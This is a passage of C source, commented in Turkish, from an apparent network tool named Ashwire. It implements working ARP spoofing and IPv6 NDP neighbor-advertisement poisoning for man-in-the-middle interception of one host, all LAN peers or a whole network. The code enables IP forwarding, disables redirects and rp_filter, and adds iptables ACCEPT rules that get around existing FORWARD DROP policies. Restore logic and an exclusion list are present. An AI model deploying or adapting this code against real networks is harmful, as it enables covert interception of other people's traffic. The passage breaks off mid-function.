            g_target_mac_valid = 1;
            fprintf(stderr, "[ARP_SPOOF] Hedef MAC: %02x:%02x:%02x:%02x:%02x:%02x\n",
                    g_target_mac[0], g_target_mac[1], g_target_mac[2],
                    g_target_mac[3], g_target_mac[4], g_target_mac[5]);
        } else {
            fprintf(stderr, "[ARP_SPOOF] Uyari: hedef MAC cozulemedi: %s\n", g_spoof_target_ip);
        }
    }

    /* Kendi MAC'imizi al */
    spoof_get_own_mac(g_spoof_iface, g_my_mac);

    fprintf(stderr, "[ARP_SPOOF] Baslatildi: %s <-> %s (iface: %s)%s\n",
            single_mode ? g_spoof_target_ip : "<TUM AG>",
            g_spoof_gateway_ip, g_spoof_iface,
            single_mode ? "" : " [coklu hedef modu]");

    /* Watchdog zamanlari: baslangicta herkes "yeni goruldu" sayilir */
    g_target_last_seen = (double)time(NULL);
    g_dai_warning = 0;
    g_spoof_forward_seen = 0;
    g_spoof_eval_done = 0;
    g_spoof_start_ms = spoof_now_ms();
    g_restore_sent_total = 0;
    platform_mutex_lock(&g_spoof_lock);
    for (int i = 0; i < g_spoof_target_count; i++)
        g_spoof_targets[i].last_seen = g_target_last_seen;
    spoof_journal_rebuild_locked();
    platform_mutex_unlock(&g_spoof_lock);

    while (g_arp_spoof_running) {
        platform_mutex_lock(&g_spoof_lock);
        if (single_mode) {
            if (g_target_mac_valid) {
                /* Hedefe söyle: "Gateway benim" */
                send_arp_reply(raw_fd, g_spoof_iface,
                               g_my_mac, g_spoof_gateway_ip,
                               g_target_mac, g_spoof_target_ip);
                /* Gateway'e söyle: "Hedef benim" */
                send_arp_reply(raw_fd, g_spoof_iface,
                               g_my_mac, g_spoof_target_ip,
                               g_gateway_mac, g_spoof_gateway_ip);

                /* TAM MITM: hedefin LAN partnerleriyle trafigi de bizden
                 * gecsin. Hedefe: "partner'in IP'si benim" (hedef => partner
                 * yonunde trafigi bize yonlendir), partnere: "hedefin IP'si
                 * benim" (partner => hedef trafigini bize yonlendir). */
                if (g_full_mitm_mode) {
                    for (int i = 0; i < g_spoof_partner_count; i++) {
                        SpoofTarget *pt = &g_spoof_partners[i];
                        if (!pt->mac_valid || !pt->ip[0]) continue;
                        send_arp_reply(raw_fd, g_spoof_iface,
                                       g_my_mac, pt->ip,
                                       g_target_mac, g_spoof_target_ip);
                        send_arp_reply(raw_fd, g_spoof_iface,
                                       g_my_mac, g_spoof_target_ip,
                                       pt->mac, pt->ip);
                    }
                }
            }
        } else {
            /* Tum hedefleri zehirle: her cihaz icin 2 ARP Reply */
            for (int i = 0; i < g_spoof_target_count; i++) {
                SpoofTarget *t = &g_spoof_targets[i];
                if (!t->mac_valid) continue;
                send_arp_reply(raw_fd, g_spoof_iface,
                               g_my_mac, g_spoof_gateway_ip,
                               t->mac, t->ip);
                send_arp_reply(raw_fd, g_spoof_iface,
                               g_my_mac, t->ip,
                               g_gateway_mac, g_spoof_gateway_ip);
            }
        }
        spoof_journal_rebuild_locked();
        platform_mutex_unlock(&g_spoof_lock);

        /* Watchdog: sessiz hedefleri yeniden zehirle + NDP (IPv6) zehirle */
        arp_spoof_watchdog(raw_fd, single_mode);
        if (g_ndp_running && g_gateway_v6_valid && g_ndp_raw_fd >= 0)
            ndp_poison_cycle(g_ndp_raw_fd, g_spoof_iface);

        /* DAI / Client Isolation: 5 sn icinde yonlendirilen tekil trafik yoksa uyar */
        if (!g_spoof_eval_done && g_spoof_start_ms > 0 &&
            (spoof_now_ms() - g_spoof_start_ms) >= 5000) {
            g_spoof_eval_done = 1;
            if (!g_spoof_forward_seen) {
                g_dai_warning = 1;
                fprintf(stderr, "[ARP_SPOOF] UYARI: %s\n", arp_spoof_dai_warning_text());
            }
        }

        /* 1 saniyede bir tekrarla (ARP cache yenileme) */
        for (int i = 0; i < 10 && g_arp_spoof_running; i++)
            platform_sleep_ms(100);
    }

    /* ===== TEMİZLİK: Gerçek ARP bilgilerini geri yükle ===== */
    platform_mutex_lock(&g_spoof_lock);
    fprintf(stderr, "[ARP_SPOOF] ARP cache geri yukleniyor (%d hedef)...\n",
            single_mode ? 1 : g_spoof_target_count);
    if (single_mode) {
        if (g_target_mac_valid) {
            for (int r = 0; r < 4; r++) {
                send_arp_reply(raw_fd, g_spoof_iface,
                               g_gateway_mac, g_spoof_gateway_ip,
                               g_target_mac, g_spoof_target_ip);
                send_arp_reply(raw_fd, g_spoof_iface,
                               g_target_mac, g_spoof_target_ip,
                               g_gateway_mac, g_spoof_gateway_ip);
                if (r < 3) platform_sleep_ms(10);
            }
            /* TAM MITM: partnerlerin ARP cache'lerini geri yukle —
             * hedefe partnerlerin gercek MAC'ini, partnerlere hedefin
             * gercek MAC'ini bildir */
            if (g_full_mitm_mode) {
                for (int i = 0; i < g_spoof_partner_count; i++) {
                    SpoofTarget *pt = &g_spoof_partners[i];
                    if (!pt->mac_valid || !pt->ip[0]) continue;
                    for (int r = 0; r < 2; r++) {
                        send_arp_reply(raw_fd, g_spoof_iface,
                                       pt->mac, pt->ip,
                                       g_target_mac, g_spoof_target_ip);
                        send_arp_reply(raw_fd, g_spoof_iface,
                                       g_target_mac, g_spoof_target_ip,
                                       pt->mac, pt->ip);
                    }
                    platform_sleep_ms(5);
                }
            }
        }
    } else {
        for (int i = 0; i < g_spoof_target_count; i++) {
            SpoofTarget *t = &g_spoof_targets[i];
            if (!t->mac_valid) continue;
            for (int r = 0; r < 2; r++) {
                send_arp_reply(raw_fd, g_spoof_iface,
                               g_gateway_mac, g_spoof_gateway_ip,
                               t->mac, t->ip);
                send_arp_reply(raw_fd, g_spoof_iface,
                               t->mac, t->ip,
                               g_gateway_mac, g_spoof_gateway_ip);
            }
            platform_sleep_ms(5);
        }
    }
    platform_mutex_unlock(&g_spoof_lock);

    /* IPv6 zehirleme soketini kapat */
    if (g_ndp_raw_fd >= 0) {
        close(g_ndp_raw_fd);
        g_ndp_raw_fd = -1;
    }
    g_ndp_running = 0;

    close(raw_fd);
    g_arp_raw_fd = -1;
    g_restore_fd = -1;
    g_restore_ifindex = 0;
    g_restore_active = -1;
    g_gateway_mac_valid = 0;
    g_gateway_v6_valid = 0;
    g_gateway_v6_mac_valid = 0;
    g_target_last_seen = 0.0;
    g_spoof_start_ms = 0;
    g_spoof_thread_alive = 0;
    fprintf(stderr, "[ARP_SPOOF] Durduruldu, ARP cache temizlendi.\n");
    return NULL;
}

/* --- IP Forwarding ac/kapa (orijinal deger yedeklenir, tekrar cagri guvenli) --- */
static int proc_sys_read_int(const char *path) {
    FILE *f = fopen(path, "r");
    if (!f) return -1;
    int v = -1;
    if (fscanf(f, "%d", &v) != 1) v = -1;
    fclose(f);
    return v;
}

static int proc_sys_write_int(const char *path, int val) {
    FILE *f = fopen(path, "w");
    if (!f) return -1;
    int rc = (fprintf(f, "%d", val) > 0) ? 0 : -1;
    fclose(f);
    return rc;
}

static int  g_sysctl_saved = 0;
static int  g_orig_redir_all = -1;
static int  g_orig_redir_def = -1;
static int  g_orig_redir_if  = -1;
static int  g_orig_rp_if     = -1;
static char g_sysctl_iface[MAX_IFACE_LEN] = {0};
static int  g_ipt_fwd_added = 0;
static char g_ipt_fwd_iface[MAX_IFACE_LEN] = {0};

static int spoof_exec_quiet(const char *bin, char *const argv[]) {
    if (!bin || !argv) return -1;
    pid_t pid = fork();
    if (pid < 0) return -1;
    if (pid == 0) {
        int devnull = open("/dev/null", O_RDWR);
        if (devnull >= 0) {
            dup2(devnull, STDIN_FILENO);
            dup2(devnull, STDOUT_FILENO);
            dup2(devnull, STDERR_FILENO);
            if (devnull > 2) close(devnull);
        }
        execvp(bin, argv);
        _exit(127);
    }
    int status = 0;
    while (waitpid(pid, &status, 0) < 0) {
        if (errno != EINTR) return -1;
    }
    return (WIFEXITED(status) && WEXITSTATUS(status) == 0) ? 0 : -1;
}

static const char *spoof_find_iptables(void) {
    if (access("/usr/sbin/iptables", X_OK) == 0) return "/usr/sbin/iptables";
    if (access("/sbin/iptables", X_OK) == 0) return "/sbin/iptables";
    return "iptables";
}

/* Docker/UFW/firewalld FORWARD DROP politikasini asmak icin yalnizca
 * izlenen arayuzde (in=out=iface) gecici FORWARD ACCEPT kurali ekler/kaldirir.
 * ARBITER ASHWIRE_SB zinciri 1. sirada ise onun altina (2. sira) eklenir,
 * boylece engelleme kurallari her zaman oncelikli kalir. */
static void spoof_ipt_forward_allow(const char *iface, int enable) {
    const char *ipt = spoof_find_iptables();
    if (enable) {
        if (g_ipt_fwd_added) return;
        if (!iface || !iface[0] || !platform_iface_is_valid(iface)) return;
        char *chk[] = { (char *)ipt, "-C", "FORWARD", "-i", (char *)iface,
                        "-o", (char *)iface, "-j", "ACCEPT", NULL };
        if (spoof_exec_quiet(ipt, chk) == 0) return;

        /* ASHWIRE_SB zinciri FORWARD 1. sirada bagliysa pos 2'ye koy */
        char *chk_sb[] = { (char *)ipt, "-C", "FORWARD", "-j", "ASHWIRE_SB", NULL };
        const char *pos = (spoof_exec_quiet(ipt, chk_sb) == 0) ? "2" : "1";
        char *add[] = { (char *)ipt, "-I", "FORWARD", (char *)pos,
                        "-i", (char *)iface, "-o", (char *)iface,
                        "-j", "ACCEPT", NULL };
        if (spoof_exec_quiet(ipt, add) == 0) {
            g_ipt_fwd_added = 1;
            snprintf(g_ipt_fwd_iface, sizeof(g_ipt_fwd_iface), "%s", iface);
            fprintf(stderr, "[ARP_SPOOF] iptables FORWARD ACCEPT eklendi (iface=%s, pos=%s)\n",
                    iface, pos);
        }
    } else {
        if (!g_ipt_fwd_added || !g_ipt_fwd_iface[0]) return;
        char *del[] = { (char *)ipt, "-D", "FORWARD", "-i", g_ipt_fwd_iface,
                        "-o", g_ipt_fwd_iface, "-j", "ACCEPT", NULL };
        spoof_exec_quiet(ipt, del);
        fprintf(stderr, "[ARP_SPOOF] iptables FORWARD ACCEPT kaldirildi (iface=%s)\n",
                g_ipt_fwd_iface);
        g_ipt_fwd_added = 0;
        g_ipt_fwd_iface[0] = '\0';
    }
}

void enable_ip_forward(void) {
    if (!g_ip_forward_saved) {
        int orig = proc_sys_read_int("/proc/sys/net/ipv4/ip_forward");
        g_ip_forward_original = (orig >= 0) ? orig : 0;
        g_ip_forward_saved = 1;
    }
    if (proc_sys_write_int("/proc/sys/net/ipv4/ip_forward", 1) == 0) {
        fprintf(stderr, "[ARP_SPOOF] IP forwarding acildi (onceki: %d)\n", g_ip_forward_original);
    } else {
        fprintf(stderr, "[ARP_SPOOF] IP forwarding acilamadi (root gerekli)\n");
    }

    /* Ayni arayuzden yonlendirmede ICMP Redirect ve strict rp_filter paket
     * dusurmesini onle; durduruldugunda orijinal degerlere geri dondurulur. */
    if (!g_sysctl_saved) {
        g_orig_redir_all = proc_sys_read_int("/proc/sys/net/ipv4/conf/all/send_redirects");
        g_orig_redir_def = proc_sys_read_int("/proc/sys/net/ipv4/conf/default/send_redirects");
        g_orig_redir_if = -1;
        g_orig_rp_if = -1;
        g_sysctl_iface[0] = '\0';
        if (g_spoof_iface[0] && platform_iface_is_valid(g_spoof_iface)) {
            char p[128];
            snprintf(g_sysctl_iface, sizeof(g_sysctl_iface), "%s", g_spoof_iface);
            snprintf(p, sizeof(p), "/proc/sys/net/ipv4/conf/%s/send_redirects", g_sysctl_iface);
            g_orig_redir_if = proc_sys_read_int(p);
            snprintf(p, sizeof(p), "/proc/sys/net/ipv4/conf/%s/rp_filter", g_sysctl_iface);
            g_orig_rp_if = proc_sys_read_int(p);
        }
        g_sysctl_saved = 1;
    }
    proc_sys_write_int("/proc/sys/net/ipv4/conf/all/send_redirects", 0);
    proc_sys_write_int("/proc/sys/net/ipv4/conf/default/send_redirects", 0);
    if (g_sysctl_iface[0]) {
        char p[128];
        snprintf(p, sizeof(p), "/proc/sys/net/ipv4/conf/%s/send_redirects", g_sysctl_iface);
        proc_sys_write_int(p, 0);
        snprintf(p, sizeof(p), "/proc/sys/net/ipv4/conf/%s/rp_filter", g_sysctl_iface);
        proc_sys_write_int(p, 0);
    }
    spoof_ipt_forward_allow(g_spoof_iface, 1);
}

void disable_ip_forward(void) {
    spoof_ipt_forward_allow(NULL, 0);
    if (g_sysctl_saved) {
        if (g_orig_redir_all >= 0)
            proc_sys_write_int("/proc/sys/net/ipv4/conf/all/send_redirects", g_orig_redir_all);
        if (g_orig_redir_def >= 0)
            proc_sys_write_int("/proc/sys/net/ipv4/conf/default/send_redirects", g_orig_redir_def);
        if (g_sysctl_iface[0]) {
            char p[128];
            if (g_orig_redir_if >= 0) {
                snprintf(p, sizeof(p), "/proc/sys/net/ipv4/conf/%s/send_redirects", g_sysctl_iface);
                proc_sys_write_int(p, g_orig_redir_if);
            }
            if (g_orig_rp_if >= 0) {
                snprintf(p, sizeof(p), "/proc/sys/net/ipv4/conf/%s/rp_filter", g_sysctl_iface);
                proc_sys_write_int(p, g_orig_rp_if);
            }
        }
        g_sysctl_saved = 0;
        g_sysctl_iface[0] = '\0';
    }
    if (!g_ip_forward_saved) return;
    int val = (g_ip_forward_original > 0) ? 1 : 0;
    if (proc_sys_write_int("/proc/sys/net/ipv4/ip_forward", val) == 0)
        fprintf(stderr, "[ARP_SPOOF] IP forwarding eski degerine donduruldu: %d\n", val);
    g_ip_forward_saved = 0;
}

/* ==================================================================
 *   NDP (IPv6) ZEHIRLEME — ARP spoof'un IPv6 karsiligi
 *   Hedefin NDP cache'ine "gateway'in link-local adresi = bizim MAC"
 *   NDP Neighbor Advertisement (NA) kareleri ile yazilir.
 * ================================================================== */

/* MAC -> IPv6 link-local adres (EUI-64 donusumu, RFC 4291) */
static int mac_to_linklocal(const unsigned char mac[6], char *out, int out_len) {
    if (!mac || !out || out_len < INET6_ADDRSTRLEN) return -1;
    unsigned char ll[16] = {0};
    ll[0] = 0xfe; ll[1] = 0x80;
    ll[8]  = mac[0] ^ 0x02;   /* U/L bitini cevir */
    ll[9]  = mac[1];
    ll[10] = mac[2];
    ll[11] = 0xff;
    ll[12] = 0xfe;
    ll[13] = mac[3];
    ll[14] = mac[4];
    ll[15] = mac[5];
    if (inet_ntop(AF_INET6, ll, out, out_len) == NULL) return -1;
    return 0;
}

static int hexch(char c) {
    if (c >= '0' && c <= '9') return c - '0';
    if (c >= 'a' && c <= 'f') return c - 'a' + 10;
    if (c >= 'A' && c <= 'F') return c - 'A' + 10;
    return -1;
}

static int ipv6_hex_to_bin(const char *s, unsigned char out[16]) {
    if (!s) return -1;
    for (int i = 0; i < 16; i++) {
        int hi = hexch(s[2 * i]);
        int lo = hexch(s[2 * i + 1]);
        if (hi < 0 || lo < 0) return -1;
        out[i] = (unsigned char)((hi << 4) | lo);
    }
    return 0;
}

/* Gateway IPv6 link-local adresini bul:
 * 1) /proc/net/ipv6_route default (::/0) kuralinin next-hop adresi
 * 2) olmazsa gateway MAC'inden EUI-64 uret */
static int ndp_resolve_gateway_v6(char *gw6, int gw6_len) {
    if (!gw6 || gw6_len < INET6_ADDRSTRLEN) return -1;
    FILE *f = fopen("/proc/net/ipv6_route", "r");
    if (f) {
        char line[512];
        while (fgets(line, sizeof(line), f)) {
            char dst[40] = {0}, src[40] = {0}, nxt[40] = {0};
            unsigned int dlen = 0, slen = 0;
            /* sutunlar: dest dlen src slen next metric ref use iface */
            if (sscanf(line, "%39s %x %39s %x %39s %x %*s %*s",
                       dst, &dlen, src, &slen, nxt, &slen) < 5)
                continue;
            (void)dst; (void)src; (void)slen;
            int all_zero = 1;
            for (int i = 0; i < 32; i++)
                if (dst[i] != '0') { all_zero = 0; break; }
            if (all_zero && dlen == 0) {   /* ::/0 default kurali */
                unsigned char bin[16];
                if (ipv6_hex_to_bin(nxt, bin) == 0 &&
                    bin[0] == 0xfe && (bin[1] & 0xc0) == 0x80 &&
                    inet_ntop(AF_INET6, bin, gw6, gw6_len) != NULL) {
                    fclose(f);
                    return 0;
                }
            }
        }
        fclose(f);
    }
    /* Fallback: gateway MAC -> EUI-64 link-local */
    if (g_gateway_mac_valid && mac_to_linklocal(g_gateway_mac, gw6, gw6_len) == 0)
        return 0;
    return -1;
}

/* ICMPv6 checksum (RFC 4443 pseudo-header ile) */
static unsigned short icmp6_checksum(const unsigned char *src, const unsigned char *dst,
                                     const unsigned char *payload, int payload_len) {
    unsigned long sum = 0;
    for (int i = 0; i < 16; i += 2) {
        sum += ((unsigned int)src[i] << 8) | src[i + 1];
        sum += ((unsigned int)dst[i] << 8) | dst[i + 1];
    }
    int nh = 58;   /* ICMPv6 */
    sum += (unsigned int)(payload_len >> 16) + (unsigned int)(payload_len & 0xFFFF);
    sum += (unsigned int)nh;
    for (int i = 0; i < payload_len; i += 2) {
        unsigned int w = payload[i];
        if (i + 1 < payload_len) w = (w << 8) | payload[i + 1];
        sum += w;
    }
    while (sum >> 16) sum = (sum & 0xFFFF) + (sum >> 16);
    return (unsigned short)(~sum);
}

/* 86 baytlik NDP NA zehirleme karesi gonder */
static void ndp_send_na(int raw_fd, const char *iface,
                        const unsigned char *src_mac, const char *src_v6,
                        const unsigned char *tgt_mac, const char *tgt_v6,
                        int flags) {
    if (raw_fd < 0 || !src_mac || !src_v6 || !tgt_mac || !tgt_v6) return;
    unsigned char f[86];
    memset(f, 0, sizeof(f));

    /* Ethernet header (14) */
    memcpy(f, tgt_mac, 6);
    memcpy(f + 6, src_mac, 6);
    f[12] = 0x86; f[13] = 0xDD;              /* EtherType: IPv6 */

    /* IPv6 header (40) */
    f[14] = 0x60;                            /* versiyon 6 */
    f[19] = 0x20;                            /* payload uzunlugu = 32 */
    f[20] = 58;                              /* next header: ICMPv6 */
    f[21] = 255;                             /* hop limit */
    inet_pton(AF_INET6, src_v6, f + 22);
    inet_pton(AF_INET6, tgt_v6, f + 38);

    /* ICMPv6 Neighbor Advertisement (32: baslik 24 + TLL 8) */
    f[54] = 136;                             /* NA tipi */
    f[58] = (unsigned char)((flags >> 24) & 0xFF);   /* R|S|O bayraklari */
    f[59] = (unsigned char)((flags >> 16) & 0xFF);
    f[60] = (unsigned char)((flags >> 8) & 0xFF);
    f[61] = (unsigned char)(flags & 0xFF);
    inet_pton(AF_INET6, src_v6, f + 62);     /* hedef adres (RFC 4861: zehirlenen adres) */
    f[78] = 2;                               /* Target Link-Layer (TLL) secenegi */
    f[79] = 1;                               /* uzunluk: 8 bayt */
    memcpy(f + 80, src_mac, 6);

    unsigned short cs = icmp6_checksum(f + 22, f + 38, f + 54, 32);
    f[56] = (unsigned char)(cs >> 8);
    f[57] = (unsigned char)(cs & 0xFF);

    struct sockaddr_ll addr;
    memset(&addr, 0, sizeof(addr));
    addr.sll_family   = AF_PACKET;
    addr.sll_ifindex  = if_nametoindex(iface);
    addr.sll_protocol = htons(ETH_P_IPV6);
    memcpy(addr.sll_addr, tgt_mac, 6);
    addr.sll_halen    = 6;
    sendto(raw_fd, f, 86, 0, (struct sockaddr *)&addr, sizeof(addr));
}

/* Zehirleme dongusu: kilidi kendisi alir, arp_spoof_loop her 1 sn cagirir */
static void ndp_poison_cycle(int raw_fd, const char *iface) {
    int my_mac_zero = 1;
    for (int i = 0; i < 6; i++) if (g_my_mac[i]) { my_mac_zero = 0; break; }
    if (raw_fd < 0 || !g_gateway_v6_valid || my_mac_zero) return;
    int single_mode = (g_spoof_target_ip[0] != '\0');
    platform_mutex_lock(&g_spoof_lock);
    if (single_mode) {
        if (g_target_mac_valid) {
            char tgt6[INET6_ADDRSTRLEN];
            if (mac_to_linklocal(g_target_mac, tgt6, sizeof(tgt6)) == 0) {
                /* Hedefe: "gateway'in link-local'i benim" (R=1 | O=1 per RFC 4861 so default route stays valid) */
                ndp_send_na(raw_fd, iface, g_my_mac, g_gateway_v6,
                            g_target_mac, tgt6, 0xA0000000u);
                /* Gateway'e: "hedefin link-local'i benim" (O=1) */
                ndp_send_na(raw_fd, iface, g_my_mac, tgt6,
                            g_gateway_v6_mac, g_gateway_v6, 0x20000000u);
            }
        }
    } else {
        /* Tum ag modu: all-nodes multicast NA MUST have S=0, and gateway NA needs R=1|O=1 (0xA0000000) */
        unsigned char bcast_mac[6] = {0x33, 0x33, 0x00, 0x00, 0x00, 0x01};
        ndp_send_na(raw_fd, iface, g_my_mac, g_gateway_v6,
                    bcast_mac, "ff02::1", 0xA0000000u);
        for (int i = 0; i < g_spoof_target_count; i++) {
            SpoofTarget *t = &g_spoof_targets[i];
            if (!t->mac_valid || !t->ip[0]) continue;
            char tgt6[INET6_ADDRSTRLEN];
            if (mac_to_linklocal(t->mac, tgt6, sizeof(tgt6)) != 0) continue;
            ndp_send_na(raw_fd, iface, g_my_mac, g_gateway_v6,
                        t->mac, tgt6, 0xA0000000u);
        }
    }
    platform_mutex_unlock(&g_spoof_lock);
}

/* --- IPv6 forwarding ac/kapa (orijinal deger saklanir) --- */
void enable_ipv6_forward(void) {
    if (!g_ipv6_forward_saved) {
        int orig = proc_sys_read_int("/proc/sys/net/ipv6/conf/all/forwarding");
        g_ipv6_forward_original = (orig >= 0) ? orig : 0;
        g_ipv6_forward_saved = 1;
    }
    if (proc_sys_write_int("/proc/sys/net/ipv6/conf/all/forwarding", 1) == 0)
        fprintf(stderr, "[NDP] IPv6 forwarding acildi (onceki: %d)\n", g_ipv6_forward_original);
    else
        fprintf(stderr, "[NDP] IPv6 forwarding acilamadi (root gerekli)\n");
}

void disable_ipv6_forward(void) {
    if (!g_ipv6_forward_saved) return;
    int val = (g_ipv6_forward_original > 0) ? 1 : 0;
    if (proc_sys_write_int("/proc/sys/net/ipv6/conf/all/forwarding", val) == 0)
        fprintf(stderr, "[NDP] IPv6 forwarding eski degerine donduruldu: %d\n", val);
    g_ipv6_forward_saved = 0;
}

/* --- Public API --- */
static void spoof_lock_ensure_init(void) {
    if (!g_spoof_lock_init) {
        platform_mutex_init(&g_spoof_lock);
        g_spoof_lock_init = 1;
    }
}

static _Atomic int g_arp_thread_joinable = 0;

void arp_spoof_start(const char *target_ip, const char *gateway_ip, const char *iface) {
    if (hands_off(target_ip, NULL)) { fprintf(stderr, "[ARP_SPOOF] %s: " HANDS_OFF_WHY "\n", target_ip); return; }
    if (demo_is_active()) {
        spoof_lock_ensure_init();
        if (target_ip) strncpy(g_spoof_target_ip, target_ip, sizeof(g_spoof_target_ip) - 1);
        if (gateway_ip) strncpy(g_spoof_gateway_ip, gateway_ip, sizeof(g_spoof_gateway_ip) - 1);
        if (iface) strncpy(g_spoof_iface, iface, sizeof(g_spoof_iface) - 1);
        g_arp_spoof_running = 1;
        return;
    }
    if (g_arp_spoof_running) return;
    if (!target_ip || !gateway_ip || !iface) return;

    spoof_lock_ensure_init();
    spoof_guards_install();
    g_dai_warning = 0;
    g_spoof_forward_seen = 0;
    g_spoof_eval_done = 0;
    g_spoof_start_ms = 0;
    g_restore_sent_total = 0;

    strncpy(g_spoof_target_ip, target_ip, sizeof(g_spoof_target_ip) - 1);
    strncpy(g_spoof_gateway_ip, gateway_ip, sizeof(g_spoof_gateway_ip) - 1);
    strncpy(g_spoof_iface, iface, sizeof(g_spoof_iface) - 1);
    g_spoof_target_count = 0;   /* coklu hedef modunu kapat */

    /* IP forwarding aç (yoksa MITM paketleri düşer) */
    enable_ip_forward();
    {
        const char *ndp_env = getenv("ASHWIRE_ENABLE_NDP_SPOOF");
        if (ndp_env && strcmp(ndp_env, "1") == 0)
            enable_ipv6_forward();
    }

    g_arp_spoof_running = 1;
    if (platform_thread_create(&g_arp_thread, arp_spoof_loop, NULL) == 0)
        g_arp_thread_joinable = 1;
    else
        g_arp_spoof_running = 0;
}

/* Tum agi dinleme: hedef listesi arp_spoof_sync_targets ile beslenir */
void arp_spoof_start_all(const char *gateway_ip, const char *iface) {
    if (demo_is_active()) {
        spoof_lock_ensure_init();
        if (gateway_ip) strncpy(g_spoof_gateway_ip, gateway_ip, sizeof(g_spoof_gateway_ip) - 1);
        if (iface) strncpy(g_spoof_iface, iface, sizeof(g_spoof_iface) - 1);
        g_spoof_target_ip[0] = '\0';
        g_arp_spoof_running = 1;
        return;
    }
    if (g_arp_spoof_running) return;
    if (!gateway_ip || !iface) return;

    spoof_lock_ensure_init();
    spoof_guards_install();
    g_dai_warning = 0;
    g_spoof_forward_seen = 0;
    g_spoof_eval_done = 0;
    g_spoof_start_ms = 0;
    g_restore_sent_total = 0;

    strncpy(g_spoof_gateway_ip, gateway_ip, sizeof(g_spoof_gateway_ip) - 1);
    strncpy(g_spoof_iface, iface, sizeof(g_spoof_iface) - 1);
    g_spoof_target_ip[0] = '\0';   /* coklu hedef modu */
    g_spoof_target_count = 0;

    enable_ip_forward();
    {
        const char *ndp_env = getenv("ASHWIRE_ENABLE_NDP_SPOOF");
        if (ndp_env && strcmp(ndp_env, "1") == 0)
            enable_ipv6_forward();
    }

    g_arp_spoof_running = 1;
    if (platform_thread_create(&g_arp_thread, arp_spoof_loop, NULL) == 0)
        g_arp_thread_joinable = 1;
    else
        g_arp_spoof_running = 0;
    fprintf(stderr, "[ARP_SPOOF] Tum ag izleme modu baslatildi (iface=%s)\n", iface);
}

/* Tarayici sonuclarindan hedef listesini guncelle (GUI her ~2 sn cagirir) */
void arp_spoof_sync_targets(const Device *devices, int count,
                            const char *gateway_ip, const char *local_ip) {
    spoof_lock_ensure_init();
    platform_mutex_lock(&g_spoof_lock);

    /* Eski hedefleri (MAC dahil) sakla — cikarilanlarin ARP'si aninda duzeltilir */
    SpoofTarget old_targets[MAX_SPOOF_TARGETS];
    int old_count = g_spoof_target_count;
    if (old_count > MAX_SPOOF_TARGETS) old_count = MAX_SPOOF_TARGETS;
    for (int i = 0; i < old_count; i++)
        old_targets[i] = g_spoof_targets[i];

    g_spoof_target_count = 0;
    if (devices && count > 0) {
        for (int i = 0; i < count && g_spoof_target_count < MAX_SPOOF_TARGETS; i++) {
            const Device *d = &devices[i];
            if (!d->ip[0] || !d->mac[0]) continue;
            if (gateway_ip && strcmp(d->ip, gateway_ip) == 0) continue;
            if (hands_off(d->ip, d->mac)) continue;
            if (local_ip && strcmp(d->ip, local_ip) == 0) continue;
            SpoofTarget *t = &g_spoof_targets[g_spoof_target_count];
            memset(t, 0, sizeof(*t));
            snprintf(t->ip, sizeof(t->ip), "%s", d->ip);
            /* Ayni hedef onceki listede varsa last_seen degerini tasi */
            t->last_seen = 0.0;
            for (int k = 0; k < old_count; k++) {
                if (old_targets[k].last_seen > 0 &&
                    strcmp(old_targets[k].ip, d->ip) == 0) {
                    t->last_seen = old_targets[k].last_seen;
                    break;
                }
            }
            if (spoof_parse_mac(d->mac, t->mac) == 0) {
                t->mac_valid = 1;
                g_spoof_target_count++;
            } else {
                t->mac_valid = 0;
            }
        }
    }

    /* Listeden cikarilan hedefleri topla */
    SpoofTarget removed[MAX_SPOOF_TARGETS];
    int rem_count = 0;
    for (int k = 0; k < old_count; k++) {
        if (!old_targets[k].mac_valid || !old_targets[k].ip[0]) continue;
        int still_in = 0;
        for (int j = 0; j < g_spoof_target_count; j++) {
            if (strcmp(old_targets[k].ip, g_spoof_targets[j].ip) == 0) {
                still_in = 1;
                break;
            }
        }
        if (!still_in && rem_count < MAX_SPOOF_TARGETS)
            removed[rem_count++] = old_targets[k];
    }

    int can_restore = (g_arp_spoof_running && !g_spoof_target_ip[0] &&
                       g_arp_raw_fd >= 0 && g_gateway_mac_valid &&
                       g_spoof_gateway_ip[0] && g_spoof_iface[0]);
    int restore_fd = g_arp_raw_fd;
    unsigned char gw_mac[6];
    char gw_ip[MAX_IP_LEN];
    char iface[MAX_IFACE_LEN];
    if (can_restore) {
        memcpy(gw_mac, g_gateway_mac, 6);
        snprintf(gw_ip, sizeof(gw_ip), "%s", g_spoof_gateway_ip);
        snprintf(iface, sizeof(iface), "%s", g_spoof_iface);
    }

    spoof_journal_rebuild_locked();
    platform_mutex_unlock(&g_spoof_lock);

    if (can_restore && rem_count > 0) {
        for (int i = 0; i < rem_count; i++) {
            for (int r = 0; r < 3; r++) {
                send_arp_reply(restore_fd, iface,
                               gw_mac, gw_ip,
                               removed[i].mac, removed[i].ip);
                send_arp_reply(restore_fd, iface,
                               removed[i].mac, removed[i].ip,
                               gw_mac, gw_ip);
                if (r < 2) platform_sleep_ms(5);
            }
            fprintf(stderr, "[ARP_SPOOF] Listeden cikarilan hedefin ARP tablosu onarildi: %s\n",
                    removed[i].ip);
        }
    }
}

int arp_spoof_get_target_count(void) {
    spoof_lock_ensure_init();
    platform_mutex_lock(&g_spoof_lock);
    int n = g_spoof_target_count;
    platform_mutex_unlock(&g_spoof_lock);
    return n;
}

int arp_spoof_has_target(const char *ip) {
    spoof_lock_ensure_init();
    platform_mutex_lock(&g_spoof_lock);
    int yes = spoof_is_target_ip(ip);
    platform_mutex_unlock(&g_spoof_lock);
    return yes;
}

/* TAM MITM partner listesini tarayici sonuclarindan doldur.
 * Hedefin kendisi, yerel IP ve gateway disindaki tum cihazlar partnerdir.
 * count<=0 ise liste temizlenir. */
void arp_spoof_sync_partners(const Device *devices, int count,
                             const char *target_ip, const char *local_ip,
                             const char *gateway_ip) {
    spoof_lock_ensure_init();
    platform_mutex_lock(&g_spoof_lock);
    g_spoof_partner_count = 0;
    memset(g_spoof_partners, 0, sizeof(g_spoof_partners));
    if (!devices || count <= 0) {
        spoof_journal_rebuild_locked();
        platform_mutex_unlock(&g_spoof_lock);
        return;
    }
    for (int i = 0; i < count && g_spoof_partner_count < MAX_SPOOF_PARTNERS; i++) {
        const Device *d = &devices[i];
        if (!d->ip[0] || !d->mac[0]) continue;
        if (target_ip && strcmp(d->ip, target_ip) == 0) continue;
        if (local_ip && strcmp(d->ip, local_ip) == 0) continue;
        if (gateway_ip && strcmp(d->ip, gateway_ip) == 0) continue;
        if (hands_off(d->ip, d->mac)) continue;
        SpoofTarget *t = &g_spoof_partners[g_spoof_partner_count];
        strncpy(t->ip, d->ip, sizeof(t->ip) - 1);
